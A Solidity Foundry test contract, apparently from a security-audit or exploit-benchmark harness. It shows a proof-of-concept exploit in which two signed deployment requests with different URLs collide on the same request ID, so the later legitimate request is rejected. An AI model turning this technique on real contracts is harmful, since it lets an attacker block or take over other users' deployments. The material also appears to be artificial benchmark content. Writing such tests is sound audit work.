// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    function _sign(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("L02-collision");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(pid, proposal, url1);
        bytes memory sig2 = _sign(pid, proposal, url2);

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url2, sig2);
        vm.stopPrank();

        assertEq(req1, req2, "requestIDs did not collide");

        address worker = address(0xBEEF);
        vm.prank(worker);
        bool ok = blueprint.submitDeploymentRequest(pid, req1);
        assertTrue(ok, "first request not accepted");

        vm.prank(worker);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid, req2);
    }
}
